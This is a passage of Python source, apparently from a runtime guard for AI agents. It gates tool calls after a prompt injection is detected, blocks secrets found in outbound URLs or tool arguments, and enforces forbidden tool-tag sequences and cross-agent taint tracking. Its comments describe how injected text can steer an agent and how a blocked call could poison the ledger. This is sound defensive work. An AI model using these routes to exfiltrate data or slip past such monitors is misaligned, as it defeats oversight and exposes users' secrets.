        taint = None if event.get("_script_line") else self._get_taint(session_id)
        if taint is not None and any(
            (f.get("category") == "prompt_injection_semantic" and f.get("judged")
             and not is_user_prompt(event))
            or (f.get("category") == "prompt_injection" and f.get("severity") == "CRITICAL"
                and not (f.get("ruleId") == "prompt-injection-hidden"
                         and _reads_local_source(event, self.workspace)))
            for f in findings
        ):
            taint.mark_injection(index, _what_was_read(event))
        # What may arm the gate. A proxy "prompt" is the whole conversation, the
        # user's own words included; its tool results are screened separately.
        _arm_on = self.injection_gating.get("arm_on", "external")
        _flagged = (
            bool(self.injection_gating)
            and taint is not None
            and not is_user_prompt(event)
            and not _is_pre_action_event(event)
            and (_arm_on == "all"
                 or (_arm_on == "tool_results" and (event_type != "prompt" or is_subagent_prompt(event)))
                 or _is_external_content(event))
            and any(
                f.get("category") in ("prompt_injection", "prompt_injection_semantic")
                and not f.get("contextInert")
                and (self.injection_gating.get("trigger") == "flagged"
                     or (f.get("severity") == "CRITICAL"
                         and (f.get("judged") or f.get("category") == "prompt_injection")))
                for f in findings)
        )
        if _flagged:
            taint.mark_flagged(_semantic_text(event, field_values),
                               str((event.get("metadata") or {}).get("tool_name") or event_type))
        # Scope "named" needs the flagged text, whichever check raised the flag.
        if _flagged and self.injection_gating.get("scope") == "named":
            taint.add_injected_names(_semantic_text(event, field_values))

        # ── Injection-aware gating (opt-in settings.injection_gating) ──────
        # The flagged text can still steer the next call, so a pre-action tool
        # call is refused unless the operator listed the tool in allow_tools.
        # Prompts and tool results are never gated.
        _armed = taint is not None and taint.injection_flagged
        if (
            self.injection_gating
            and _armed
            and event_type != "prompt"
            and _is_pre_action_event(event)
        ):
            from prismor.runtime.scoped_agent import _resolve_tool_name, _tool_matches
            _tool = _resolve_tool_name(event) or event_type
            _named = self.injection_gating.get("scope") != "named" or (
                _tool.lower() in getattr(taint, "injected_names", ())
            )
            if _named and not _tool_matches(_tool, self.injection_gating["allow_tools"]):
                finding_id = f"injection-gating-{index}"
                _from = str(getattr(taint, "flag", {}).get("from") or "")
                findings.append({
                    "id": f"{session_id}:{finding_id}" if session_id else finding_id,
                    "severity": "HIGH",
                    "category": "prompt_injection",
                    "title": f"Tool call '{_tool}' after a prompt injection was flagged in "
                             + (f"the output of {_from}" if _from else "this session"),
                    "evidence": _truncate(f"tool={_tool}"),
                    "eventIndex": index,
                    "ruleId": "injection-gating",
                    **_gate_verdict("warn" if self.device_mode == "observe" else self.injection_gating["action"]),
                })

        # Task-based check (settings.injection_gating.intent: judge). Covers the
        # window before any detection: the first call of a poisoned plan or tool
        # list. Once the session is tainted the gate above takes over, because
        # the "request" the judge would trust may itself be the injection (it
        # then rejects the agent's own tools). Needs the request context the
        # proxy attaches, so hook-sourced calls are never judged.
        if (
            self.injection_gating.get("intent") == "judge"
            and not _armed
            and not (taint is not None and taint.injection_detected)
            and event_type != "prompt"
            and _is_pre_action_event(event)
            and isinstance((event.get("metadata") or {}).get("intent"), dict)
        ):
            from prismor.runtime.scoped_agent import _resolve_tool_name, _tool_matches
            _tool = _resolve_tool_name(event) or event_type
            if not _tool_matches(_tool, self.injection_gating["allow_tools"]):
                from prismor.runtime import tool_intent
                _ctx = event["metadata"]["intent"]
                _model = str(self.semantic_guard_config.get("model") or "") or \
                    __import__("prismor.runtime.semantic_guard", fromlist=["default_model"]).default_model()
                if tool_intent.approves(_ctx.get("task", ""), _ctx.get("role", ""), _tool,
                                        _ctx.get("tool_description", ""), _model) is False:
                    finding_id = f"injection-gating-intent-{index}"
                    findings.append({
                        "id": f"{session_id}:{finding_id}" if session_id else finding_id,
                        "severity": "HIGH",
                        "category": "prompt_injection",
                        "title": f"Tool '{_tool}' is not needed for the user's request",
                        "evidence": _truncate(f"tool={_tool} intent=not-needed"),
                        "eventIndex": index,
                        "ruleId": "injection-gating",
                        **_gate_verdict("warn" if self.device_mode == "observe" else self.injection_gating["action"]),
                    })

        # ── MCP call arguments: enrolled (cloaked) secret by value ─────────
        # A tool call ships its arguments to the server: in the request body
        # for a remote server, over stdio for a local one (which may forward
        # them anywhere). _extract_mcp_args covers both and is empty post-call.
        _secret_in_args = _check_cloaked_secrets_in_text(_extract_mcp_args(event))
        if _secret_in_args:
            finding_id = f"cloaked-secret-in-mcp-args-{index}"
            findings.append({
                "id": f"{session_id}:{finding_id}" if session_id else finding_id,
                "severity": "CRITICAL",
                "category": "secret_exfiltration",
                "title": (
                    f"Enrolled secret '@@SECRET:{_secret_in_args}@@' "
                    f"detected in outbound MCP tool arguments"
                ),
                "evidence": "[secret value redacted from evidence]",
                "eventIndex": index,
                "ruleId": "cloaked-secret-in-mcp-args",
                "action": "block",
            })

        # ── Network event: cloaking-secret check + taint escalation ───────
        if event_type == "network":
            url = field_values.get("url", "")
            if url:
                # Check if any enrolled cloaking secret appears in the URL.
                # This catches exfiltration of any shape of key, not just the
                # well-known patterns in the YAML rule above.
                _secret_name = _check_cloaked_secrets_in_url(url)
                if _secret_name:
                    finding_id = f"cloaked-secret-in-url-{index}"
                    prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                    findings.append({
                        "id": prefixed_id,
                        "severity": "CRITICAL",
                        "category": "secret_exfiltration",
                        "title": (
                            f"Enrolled secret '@@SECRET:{_secret_name}@@' "
                            f"detected in outbound URL"
                        ),
                        "evidence": "[secret value redacted from evidence]",
                        "eventIndex": index,
                        "ruleId": "cloaked-secret-in-url",
                        "action": "block",
                    })

            if url:
                # If this session previously had a prompt injection finding,
                # any subsequent outbound network call is suspicious — escalate
                # to CRITICAL regardless of destination.
                if taint is None:
                    taint = self._get_taint(session_id)
                if taint is not None and taint.injection_detected:
                    finding_id = f"taint-escalation-{index}"
                    prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
                    findings.append({
                        "id": prefixed_id,
                        "severity": "CRITICAL",
                        "category": "secret_exfiltration",
                        "title": (
                            "Outbound network call after prompt injection detected "
                            "— possible response-blind exfiltration"
                        ),
                        "evidence": _truncate(url),
                        "eventIndex": index,
                        "ruleId": "taint-escalation",
                        "action": "block",
                        "why": (
                            "Why: "
                            + (f"`{taint.injection_source}`" if taint.injection_source else "an earlier call")
                            + " returned text that looks like a hidden instruction, and a web address "
                            "can carry data out. This lasts for the whole session, its subagents "
                            "included. A new session the user starts does not have it."
                        ),
                    })

                # Track seen domains so the taint store has context on what
                # domains this session has legitimately contacted.
                if taint is not None:
                    _domain = _extract_domain(url)
                    if _domain:
                        taint.add_domain(_domain)

        # ── Forbidden tool-tag combination (generalized lethal trifecta) ──
        # Tools carry customizable tags; a session may not COMPLETE a forbidden
        # tag set (default: untrusted_content + critical_action). Block the call
        # that completes it, before it executes. Detection lives in trifecta.py
        # (swappable); enforcement is here.
        # Not for synthetic script lines: TagLedger is a persisted, accumulating
        # per-session record, so classifying each line of a script would write
        # the ledger hundreds of times and could complete an incompatible-tag
        # pair (e.g. untrusted_content + critical_action) from unrelated lines
        # of one file. The originating shell event is classified instead.
        if (
            self.tool_tags.get("enabled")
            and session_id
            and self.workspace is not None
            and not event.get("_script_line")
        ):
            # What the contract layer below needs from the provenance scan, so
            # the costly shell scan runs once for both.
            _ct_io: Optional[tuple] = None
            _ct_cfg: Dict[str, Any] = self.tool_tags
            try:
                from prismor.runtime.trifecta import (
                    call_text, classify_tool_tags, egress_tags, GramStore,
                    TagLedger, tool_tags_for_agent, trusted_grams,
                    CRITICAL, INFLUENCE, UNTRUSTED,
                )
                from prismor.runtime.tag_rules import compile_tool_tag_rules
                _tt_tool = str((event.get("metadata") or {}).get("tool_name") or "")
                _tt_agent = str(
                    event.get("agent_name") or event.get("agent") or "agent"
                )
                # A policy attached to this agent in the control plane rides in
                # the bundle as settings.tool_tags.agents[<name>], the same shape
                # settings.egress.agents uses. Tighten-only — see
                # trifecta.tool_tags_for_agent for why that is not optional.
                _tt_cfg = tool_tags_for_agent(
                    self.tool_tags,
                    str(event.get("agent_name") or event.get("agent") or ""),
                )
                _ct_cfg = _tt_cfg
                # Destination-derived tags let a tag rule reference where a call
                # is going, not just which tool it is — the egress verdict for
                # THIS event is already in `findings` by the time we get here.
                _extra = (
                    egress_tags(findings)
                    if _tt_cfg.get("egress_tags_enabled", True) else set()
                )
                # ── Cross-agent provenance ────────────────────────────────
                # Agents that never message each other still communicate by
                # writing files each other reads. Reading an artifact inherits
                # what its writer's session was carrying, which turns the
                # cross-agent case into the in-session one the rules below
                # already govern. See prismor.runtime.provenance.
                _prov = None
                _prov_cwd = self.workspace
                _prov_reads: List[str] = []
                _prov_writes: List[str] = []
                _prov_fetched: Set[str] = set()
                _prov_copied = False
                _prov_chain = ""
                # A replay (`ingest --discover`) re-runs old transcripts out of
                # order; letting it stamp the live store made today's sessions
                # "inherit" from a replay of last month's.
                if _tt_cfg.get("provenance_enabled", True) and not str(
                    session_id or ""
                ).startswith("replay:"):
                    from prismor.runtime import provenance as _prov
                    _prov_cwd = Path(
                        str((event.get("metadata") or {}).get("cwd") or self.workspace)
                    )
                    # One read of the store per call, not one per path
                    # candidate: a single shell command can name several.
                    _prov_known = _prov.load()
                    if event_type == "file_read":
                        _prov_reads = [str(event.get("path") or "")]
                    elif event_type == "file_write":
                        _prov_writes = [str(event.get("path") or "")]
                    elif event_type == "shell":
                        # One scan serves the reads, the writes and the
                        # downloads below; it is the costly part of the check.
                        _sc = _prov.shell_scan(
                            str(event.get("command") or ""), _prov_cwd
                        )
                        _prov_reads, _prov_writes = sorted(_sc.reads), sorted(_sc.writes)
                        _prov_fetched = _sc.fetched
                        # `cp`, `mv`, `cat a > b`: bytes from a file already
                        # marked untrusted, whoever wrote it (#443). The
                        # command line holds paths, not the content, so the
                        # influence check below can never see them.
                        # ponytail: command-wide, not per pipeline; `cat a;
                        # echo x > b` marks b too. Per-segment flow if that
                        # over-marks in practice.
                        _prov_copied = any(
                            UNTRUSTED in (
                                (_prov_known.get(_rp) or {}).get("tags") or ()
                            )
                            for _rp in _prov_reads
                        )
                    _ct_io = (_prov, _prov_known, list(_prov_reads), _prov_cwd)
                    for _rp in _prov_reads if _prov_known else ():
                        if not _rp:
                            continue
                        _entry = _prov_known.get(_prov.resolve(_rp, _prov_cwd))
                        _inherit = (
                            _prov.read_tags(_entry, session_id)
                            if isinstance(_entry, dict) else set()
                        )
                        if not _inherit:
                            continue
                        _extra |= _inherit
                        _wr = _entry.get("writer") or {}
                        _prov_chain = (
                            f"{_wr.get('agent', '?')}:{_wr.get('session', '?')}"
                            f" -> {_rp} -> {_tt_agent}:{session_id}"
                        )
                        _prov.record_read(
                            _rp, agent=_tt_agent, session=session_id,
                            tool=_tt_tool or event_type, index=index, cwd=_prov_cwd,
                        )
                        # The causal edge is worth reporting even when no rule
                        # fires: one agent acting on another's output is not
                        # visible anywhere else in the session log.
                        # The same agent re-reading its own earlier notes is
                        # ordinary work; report it only when the file carries
                        # something untrusted. Tags still inherit either way.
                        if _is_pre_action_event(event) and (
                            _wr.get("agent") != _tt_agent or UNTRUSTED in _inherit
                        ):
                            _pf = f"provenance-read-{index}"
                            findings.append({
                                "id": f"{session_id}:{_pf}" if session_id else _pf,
                                "severity": "LOW",
                                "category": "provenance",
                                "title": (
                                    f"Cross-agent read: {_tt_agent} is acting on "
                                    f"'{Path(_rp).name}', written by "
                                    f"{_wr.get('agent', '?')}"
                                    # Same agent, earlier session: taint carries
                                    # across sessions, but "cross-agent" misleads.
                                    if _wr.get("agent") != _tt_agent else
                                    f"Cross-session read: {_tt_agent} is acting on "
                                    f"'{Path(_rp).name}', written by its session "
                                    f"{str(_wr.get('session', '?'))[:8]}"
                                ),
                                "evidence": (
                                    f"chain: {_prov_chain}; "
                                    f"inherited {sorted(_inherit)}"
                                ),
                                "eventIndex": index,
                                "ruleId": "cross-agent-flow",
                                "action": "log",
                                "mode": "observe",
                            })

                _tags = classify_tool_tags(
                    event, event_type,
                    # A finding judged inert (the match is text: a commit
                    # message, a Python string, an echoed banner) says the call
                    # does NOT perform that action, so it cannot make the call
                    # critical either.
                    {f.get("category") for f in findings if not f.get("contextInert")},
                    _tt_cfg,
                    extra_tags=_extra,
                )

                # ── Influence ─────────────────────────────────────────────
                # Reading something untrusted and later doing something
                # critical is ordinary work; doing the critical thing WITH text
                # the untrusted content supplied is the attack. Only the second
                # is worth denying, so the sequence tags no longer carry a
                # block on their own — the default rule requires this tag.
                _hits: Dict[str, str] = {}
                # A call the LLM proxy judges for an agent that also has hooks:
                # the hooks keep their own session, which holds the tool results
                # the proxy has only seen as prompt text. Read it, never write it.
                _tt_meta = event.get("metadata") if isinstance(event.get("metadata"), dict) else {}
                _peer = (str(_tt_meta.get("client_session_id") or "")
                         if _tt_meta.get("surface") == "llm-proxy" else "")
                if _peer == session_id:
                    _peer = ""
                _grams = (
                    GramStore(self.workspace, session_id)
                    if _tt_cfg.get("influence_enabled", True) else None
                )
                if _grams is not None:
                    # Checked before this event's own content is recorded. A
                    # call tagged both untrusted and critical would otherwise
                    # match its own output — a shell result echoes the command
                    # that produced it — and report itself as influenced by
                    # itself.
                    if CRITICAL in _tags:
                        # Influence is text reuse, always — a session-wide
                        # injection flag is not a substitute for it. Treating
                        # the flag as influence on its own meant one
                        # prompt_injection finding anywhere in the session
                        # denied every later critical call for the rest of that
                        # session, with nothing tying the call to the
                        # injection. The injected text is in the gram store
                        # (recorded below), so a call that actually acts on it
                        # still matches, and says which phrase it reused.
                        _hits = _grams.hits(call_text(event), before=index)
                        if _peer and not _hits:
                            _hits = GramStore(self.workspace, _peer).hits(call_text(event))
                        if _hits:
                            _tags.add(INFLUENCE)
                    # Remember where this content came from, so a later call
                    # that reuses it can name the source rather than just
                    # asserting the text was seen somewhere. Content the
                    # semantic guard judged an injection is recorded whether or
                    # not its source carried the untrusted tag: an injection
                    # planted in a local fixture is not tagged by tool name or
                    # by provenance, and dropping it here would be the one way
                    # the flag above still mattered.
                    _injected_now = any(
                        f.get("category") in (
                            "prompt_injection", "prompt_injection_semantic",
                        )
                        for f in findings
                    )
                    if (UNTRUSTED in _tags or _injected_now) and event.get("response"):
                        _grams.add(
                            str(event.get("response")),
                            origin=(
                                _prov_chain
                                or f"{_tt_tool or event_type}"
                                + (f" {event.get('url')}" if event.get("url") else "")
                            ),
                            index=index,
                        )

                _ledger = (
                    TagLedger(self.workspace, session_id)
                    if (_tags or _prov_writes) else None
                )
                _done = None
                _tt_mode = self.device_mode or str(_tt_cfg.get("mode", "observe")).lower()
                if _tags:
                    if _peer:
                        _ledger.join(TagLedger(self.workspace, _peer))
                    _rules = compile_tool_tag_rules(_tt_cfg)
                    # Exempt each rule separately before choosing the strongest
                    # match: another matching rule must still be able to block.
                    _call_input = _tag_rule_call_text(event)
                    _rules = [r for r in _rules if (
                        r.source in ("incompatible", "default")
                        or not self.allowlist_match(
                            f"tag-rule:{r.rule_id}", _call_input, whole_call=True,
                        )
                    )]
                    # joined tags sit at index 0: still before this session's first event
                    _done = _ledger.completes_rules(_tags, _rules, max(index, 1) if _peer else index)
                    # A person may have approved a job of many such calls. Per
                    # rule: once one is lifted, the next match is judged.
                    _job: Optional[Dict[str, Any]] = None
                    while (
                        _done is not None and _done.get("action") == "block" and _tt_mode == "enforce"
                        and _done.get("source") not in ("incompatible", "default")
                        # No text from a page in it (and that was checked), and
                        # no injection found in this session.
                        and _grams is not None and not _hits and not _peer
                        and not (taint is not None and taint.injection_detected)
                    ):
                        from prismor.runtime import same_tool as _same_tool
                        _job = _same_tool.offer(
                            event, workspace=self.workspace, session_id=session_id,
                            agent=_tt_agent, rule_id=_done["rule_id"], tags=_tags, findings=findings, index=index,
                            rule_tags={t for r in _rules if r.rule_id == _done["rule_id"] for t in r.all_tags})
                        _grant = _same_tool.granted(_job, self.workspace) if _job else None
                        if _grant is None:
                            break
                        _gf = f"same-tool-approval-{_done['rule_id']}-{index}"
                        findings.append({
                            "id": f"{session_id}:{_gf}",
                            "severity": "LOW", "category": "approval",
                            "title": "Allowed by the user's approval for this tool",
                            "evidence": f"approval {_grant['id']}; rule: {_done.get('source')}",
                            "eventIndex": index, "ruleId": "same-tool-approval",
                            "action": "log", "mode": "observe",
                            "approvalId": _grant["id"], "approvedRule": f"tag-rule:{_done['rule_id']}",
                        })
                        _rules = [r for r in _rules if r.rule_id != _done["rule_id"]]
                        _done = _ledger.completes_rules(_tags, _rules, index)
                        _job = None
                    if _done is not None and _done.get("action") == "warn":
                        # A warn rule observes but never blocks — even under a
                        # device-level enforce override.
                        _tt_mode = "observe"
                    if _done is not None:
                        _intro = _done.get("introduced_by") or {}
                        _prior = ", ".join(
                            f"{_t} (by '{(_intro.get(_t) or {}).get('tool', '?')}')"
                            for _t in _done["set"] if _t in _intro
                        )
                        # Legacy/default rules keep the historical ruleId; DSL
                        # rules get a stable per-expression id. Both stay floor-
                        # protected via category lethal_trifecta.
                        if _done.get("source") in ("incompatible", "default"):
                            _rid = "tool-category-crossover"
                        else:
                            _rid = f"tag-rule:{_done.get('rule_id', '')}"
                        _steps = _done.get("steps") or [_done["set"]]
                        _combo = " then ".join(
                            "+".join(s) for s in _steps
                        ) if len(_steps) > 1 else ", ".join(_done["set"])
                        _fid = f"{_rid}-{index}"
                        _pfx = f"{session_id}:{_fid}" if session_id else _fid
                        _tt_finding = {
                            "id": _pfx,
                            # A warn rule reports a sequence worth looking at,
                            # not a denial. Filing that as CRITICAL alongside
                            # the blocks is how a console teaches people to
                            # scroll past CRITICALs.
                            "severity": (
                                "MEDIUM" if _done.get("action") == "warn"
                                else "CRITICAL"
                            ),
                            "category": "lethal_trifecta",
                            "title": (
                                f"Forbidden tool combination: '{_tt_tool}' completes "
                                f"tag sequence [{_combo}] in this session"
                            ),
                            "evidence": (
                                f"call adds tag(s) {_done['this_call_tags']}; "
                                f"prior: {_prior or 'n/a'}"
                                + (f"; via: {_prov_chain}" if _prov_chain else "")
                                + (
                                    "; reuses text from "
                                    + " and ".join(sorted(set(_hits.values())))
                                    + f": {sorted(_hits)[:3]}"
                                    if _hits else ""
                                )
                                + (f"; rule: {_done['source']}" if _done.get("source") not in ("incompatible", "default") else "")
                            ),
                            "eventIndex": index,
                            "ruleId": _rid,
                            "action": "block",
                            "mode": _tt_mode,
                            **({"sameTool": _job} if _job else {}),
                        }
                        if _done.get("action") == "redact":
                            # `-> redact`: rewrite the completing call rather
                            # than deny it. Category stays lethal_trifecta so
                            # the floor protection applies; the transform is
                            # the data-boundary redactor.
                            _tt_finding["action"] = "modify"
                            _tt_finding["transform"] = "pii_redact"
                            _tt_finding["severity"] = "HIGH"
                            _tt_finding["category"] = "data_boundary"
                        findings.append(_tt_finding)
                    # A blocked call never executes, so its tags must not enter
                    # the ledger: recording them would mark the forbidden set as
                    # already covered and let every later same-tagged call
                    # through (the one-denied-call-poisons-the-ledger bypass).
                    if not (_done is not None and _tt_mode == "enforce"):
                        # A warn rule is noted with the call it fired on, so it
                        # reports again only once its earlier steps recur.
                        _warned = _done is not None and _done.get("action") == "warn"
                        _ledger.record(_tags, index, _tt_tool,
                                       fired=[_done["rule_id"]] if _warned else ())

                # Stamp what this session is carrying onto everything it writes,
                # so the next agent to read it inherits the same state. The
                # writing call usually carries no tag of its own — it is the
                # session's history that matters — so this runs off the ledger,
                # not off `_tags`. Skipped for a call that is being blocked,
                # which never runs.
                if (
                    _prov is not None
                    and _prov_writes
                    and _ledger is not None
                    and _is_pre_action_event(event)
                    and not (_done is not None and _tt_mode == "enforce")
                ):
                    _carry = _prov.propagatable(set(_ledger.seen) | set(_tags))
                    # The session label travels with the file too (#532), at
                    # session granularity: audience is about what the session
                    # has seen, and a paraphrase leaks as well as a quote does.
                    _ct_carry = None
                    try:
                        from prismor.runtime import contracts as _ctw
                        if _ctw.enabled(_tt_cfg):
                            _ct_carry = _ctw.SessionLabel(
                                self.workspace, session_id,
                                _ctw.Principals(_tt_cfg.get("principals")),
                            ).at(index).carried()
                    except Exception:
                        _ct_carry = None
                    # A session that read one page does not thereby poison
                    # every file it touches for the rest of its life -- it was
                    # marking config files it edited for its own reasons, and
                    # the next session to read one inherited that. An artifact
                    # carries untrusted content only when its content shows
                    # some: the same evidence the influence check asks of an
                    # action, asked of the bytes being written.
                    if UNTRUSTED in _carry and _grams is not None:
                        _written = "\n".join(
                            str(event.get(k) or "") for k in ("content", "command")
                        )
                        _wh = _grams.hits(_written, before=index)
                        if _wh:
                            # Phrases the session also read in its own clean
                            # files, or already in the file being written, are
                            # the repo's code coming back, not the page's.
                            _wh = _grams.hits(
                                _written, before=index,
                                exclude=trusted_grams(
                                    self.workspace, session_id, _prov_writes,
                                    _prov_known, _prov_cwd,
                                ),
                            )
                        if not _wh:
                            _carry = [t for t in _carry if t != UNTRUSTED]
                    # A download is untrusted on its own account, whatever the
                    # session had read before it. Without this a shell-only
                    # agent -- Codex reaches the web through Bash, never through
                    # a tagged fetch tool -- writes untracked files.
                    for _wp in _prov_writes:
                        if not _wp:
                            continue
                        _wt = sorted(
                            set(_carry)
                            | ({UNTRUSTED} if _prov_copied or _wp in _prov_fetched else set())
                        )
                        # An empty tag set still has to reach the store when
                        # this session is the one that stamped the file: that
                        # is how a rewrite clears its own earlier mark. For any
                        # other file an empty set means "nothing to record",
                        # and record_write drops it without creating an entry.
                        _mine = (
                            (_prov_known.get(_prov.resolve(_wp, _prov_cwd)) or {})
                            .get("writer") or {}
                        ).get("session") == session_id
                        if _wt or _mine or _ct_carry:
                            _prov.record_write(
                                _wp, _wt, agent=_tt_agent,
                                session=session_id, tool=_tt_tool or event_type,
                                index=index, cwd=_prov_cwd, label=_ct_carry,
                            )
            except Exception:
                pass

            # ── Per-tool contracts (#532) ─────────────────────────────────
            # A contract says what a tool's result does to the session label
            # (`delta`, `effects`: applied once the call has succeeded) and
            # what the label must satisfy for a call to run (`requires`:
            # checked here, before it does). Detection lives in contracts.py;
            # this is enforcement. Its own try block: a tag-layer failure
            # above must not take the contract check down with it.
            try:
                from prismor.runtime import contracts as _ct
                if _ct.enabled(_ct_cfg):
                    _ct_tool = str((event.get("metadata") or {}).get("tool_name") or "")
                    _ct_pre = _is_pre_action_event(event)
                    _ct_hit, _ = _ct.resolve(event, _ct_cfg, self.workspace)
                    _ct_inherit = []
                    if _ct_io is not None and _ct_io[1]:
                        for _rp in _ct_io[2]:
                            _e = _ct_io[1].get(_ct_io[0].resolve(_rp, _ct_io[3])) if _rp else None
                            _labs = _ct_io[0].read_labels(_e, session_id) if isinstance(_e, dict) else []
                            if _labs:
                                _ct_inherit.append((_rp, _labs, _e.get("writer") or {}))
                    if _ct_hit or _ct_inherit:
                        _ct_names = _ct.Principals(_ct_cfg.get("principals"))
                        _ct_store = _ct.SessionLabel(self.workspace, session_id, _ct_names)
                        _ct_args = _ct.call_args(event)
                        _ct_mode = self.device_mode or str(_ct_cfg.get("mode", "observe")).lower()
                        _ct_denied = False
                        if _ct_pre and any(c.has_requires for c in _ct_hit):
                            # One approved call goes through; the label stays
                            # where it is, and every other contract still applies.
                            _ct_call = _tag_rule_call_text(event)
                            _ct_bad = _ct.check_requires(
                                [c for c in _ct_hit if not self.allowlist_match(
                                    f"{_ct.RULE_PREFIX}{c.contract_id}", _ct_call,
                                    whole_call=True)],
                                _ct_store.at(index), _ct_names, _ct_tool, _ct_args, event,
                            )
                            if _ct_bad:
                                findings.append(_ct.finding_for(
                                    _ct_bad, tool=_ct_tool, index=index,
                                    session_id=session_id, mode=_ct_mode))
                                _ct_denied = _ct_mode == "enforce"
                        # The result is what changes the label, so it is applied
                        # on the post event -- or on admission, for a surface
                        # that never sees the result as an event of its own.
                        if not _ct.is_failure(event) and (
                            not _ct_pre or (_ct.result_unseen(event) and not _ct_denied)
                        ):
                            _ct.apply_result(
                                _ct_store, _ct_hit, index=index, tool=_ct_tool,
                                args=_ct_args, event=event)
                            for _rp, _labs, _wr in _ct_inherit:
                                _ct.inherit(
                                    _ct_store, _labs, index=index, path=_rp, writer=_wr,
                                    tool=_ct_tool or event_type, event=event)
            except Exception:
                pass

        # Variable uses too large to substitute were matched only as written.
        if event_type == "shell":
            from prismor.runtime import payload_bounds
            findings.extend(payload_bounds.findings_for(
                payload_bounds.unread_expansion(str(event.get("command") or "")), session_id, index))

        # Normalize enforcement for code-authored (synthetic) findings: canary /
        # vault / cloaked-secret-exfil / taint / html-injection carry
        # action:"block" but no `mode`. They are intrinsic hard-floor protections
        # and must enforce regardless of default_mode. Rule-derived findings set
        # `mode` above, so setdefault is a no-op for them.
        for _f in findings:
            if "mode" not in _f:
                _f["mode"] = "enforce" if str(_f.get("action")) == "block" else "observe"
        return findings

    def _get_semantic_guard(self):
        """Lazy-instantiate the configured semantic guard. Returns None on failure."""
        if self._semantic_guard is not None:
            return self._semantic_guard if self._semantic_guard is not False else None

        cfg = self.semantic_guard_config or {}
        mode = str(cfg.get("mode", "hybrid")).lower()
        try:
            if mode in ("auto", "hybrid"):
                from prismor.runtime.semantic_guard_v2 import from_config
                self._semantic_guard = from_config(cfg)
            else:
                from prismor.runtime.semantic_guard import SemanticGuard
                self._semantic_guard = SemanticGuard(
                    model=str(cfg.get("model") or ""),
                    force_heuristic=(mode == "heuristic"),
                )
        except Exception as exc:
            sys.stderr.write(f"[prismor] semantic_guard init failed: {exc}\n")
            self._semantic_guard = False
            return None
        return self._semantic_guard

    def _judge_applies(self, event: Dict[str, Any]) -> bool:
        return bool(
            self.semantic_guard_config.get("enabled")
            and not event.get("_script_line")
            and not event.get("_bulk_scan")
            # Set on the CLI subagent: it is a Claude Code session too, so
            # its own hooks would screen the text it was asked to judge.
            and not os.environ.get("PRISMOR_SEMANTIC_SUBAGENT")
        )

    def judge_ahead(self, event: Dict[str, Any]) -> Dict[str, Any]:
        """The judge's answer for ``event``, keyed for ``JUDGED_AHEAD``. Empty
        when no model would be asked. See ``runtime.judged_ahead``."""
        guard = self._get_semantic_guard() if self._judge_applies(event) else None
        if guard is None or getattr(guard, "mode", "") in ("heuristic", "heuristic_only"):
            return {}
        from prismor.runtime.semantic_guard_v2 import ONE_CLI
        token = ONE_CLI.set(True)
        try:
            answer = self._judge(event, _extract_fields(event))
        finally:
            ONE_CLI.reset(token)
        return {self._judge_key(event, answer[0]): answer[1]} if answer else {}

    def _judge_key(self, event: Dict[str, Any], text: str) -> str:
        return json.dumps([text, _is_pre_action_event(event), self.semantic_guard_config],
                          sort_keys=True, default=str)

    def _judge(self, event: Dict[str, Any], field_values: Dict[str, str]) -> Optional[Tuple[str, Any]]:
        """``(text, verdict)`` for the event, or None when there is nothing to judge."""
        guard = self._get_semantic_guard()
        if guard is None:
            return None

        cfg = self.semantic_guard_config
        if _is_prismor_status_output(event):
            return None
        # _extract_fields joins prompt/response/content/stdout/stderr into
        # combined_text; command is normalized separately. Configurable
        # fields are kept in the YAML for future granularity, but the
        # extractor exposes them merged today.
        text = _semantic_text(event, field_values)
        if self.pii.masks_model_input(True):    # the judge is a model too
            from prismor.runtime.pii import mask_tree
            text = mask_tree(text, self.pii)
        if len(text) < 12:  # too short to be a meaningful semantic attack
            return None
        ahead = JUDGED_AHEAD.get()
        if ahead:
            answer = ahead.get(self._judge_key(event, text))
            if answer is None and self.stored and not self.backlog:
                # The call just judged, read back from the session log: masked,
                # so its text can differ. Same call, same verdict.
                answer = next(iter(ahead.values()))
            if answer is not None:
                return text, answer

        # Policy wins; PRISMOR_SEMANTIC_BUDGET_MS is the operator's default for a
        # surface that has a deadline of its own (`prismor proxy --judge-budget-ms`
        # in front of a voice agent that retries a turn after a few seconds).
        budget = float(cfg.get("budget_ms") or os.environ.get("PRISMOR_SEMANTIC_BUDGET_MS") or 0) / 1000
        # Inside a hook the watchdog's deadline caps any of these (see _judge_window).
        window = _judge_window()
        if _is_pre_action_event(event):
            limits = [b for b in (budget if budget > 0 else None, window) if b is not None]
            result = _analyze_within(guard, text, min(limits)) if limits else guard.analyze(text)
        else:
            # The tool already ran: this verdict reports and taints, it cannot
            # block. A judge round trip on every tool result was ~0.6s p50 and
            # 10s p99 of the agent's wall time (#716), so it gets a budget, and
            # while enforcement is paused (nothing to taint for) the heuristic.
            from prismor.runtime import pause as _pause
            if _pause.is_paused():
                from prismor.runtime.semantic_guard import _heuristic_analyze
                result = _heuristic_analyze(text)
            else:
                post = float(cfg.get("post_tool_budget_ms")
                             or os.environ.get("PRISMOR_SEMANTIC_POST_TOOL_BUDGET_MS") or 1500) / 1000
                limits = [b for b in (budget if budget > 0 else None, post, window) if b is not None]
                result = _analyze_within(guard, text, min(limits))
        return text, result

    def _run_semantic_layer(
        self,
        event: Dict[str, Any],
        field_values: Dict[str, str],
        index: int,
        session_id: str,
    ) -> Optional[Dict[str, Any]]:
        """Run the opt-in semantic guard on text fields. Returns one finding or None."""
        answer = self._judge(event, field_values)
        if answer is None:
            return None
        text, result = answer
        cfg = self.semantic_guard_config
        # SemanticGuardV2 returns HybridRisk; v1 returns SemanticRisk directly.
        risk = getattr(result, "final", result)
        if str(getattr(risk, "reason", "")).startswith(("[LLM fallback]", "[LLM skipped]")):
            _perf.degraded("semantic_judge:fallback")
        score = float(getattr(risk, "risk_score", 0.0))

        warn_t = float(cfg.get("warn_threshold", 0.45))
        block_t = float(cfg.get("block_threshold", 0.75))
        if score < warn_t:
            return None

        # A verdict no model produced is keyword scoring. Replayed over a real
        # machine it blocked source-code reads, SDK docs and the user's own
        # messages at 0.65-0.77 while missing most paraphrased attacks, so on
        # its own it may block only when several strong signals agree.
        judged = str(getattr(risk, "mode", "")) in ("hybrid_local_llm", "hybrid_api", "local_llm", "api")
        if not judged:
            # First-party text that only keyword-scores (#915). A model verdict
            # still stands for both.
            if _reads_agent_memory(event):
                return None
            if _is_gh_view_output(event) and not _EXFIL_TARGET.search(text):
                block_t = float("inf")  # HIGH at most, never CRITICAL
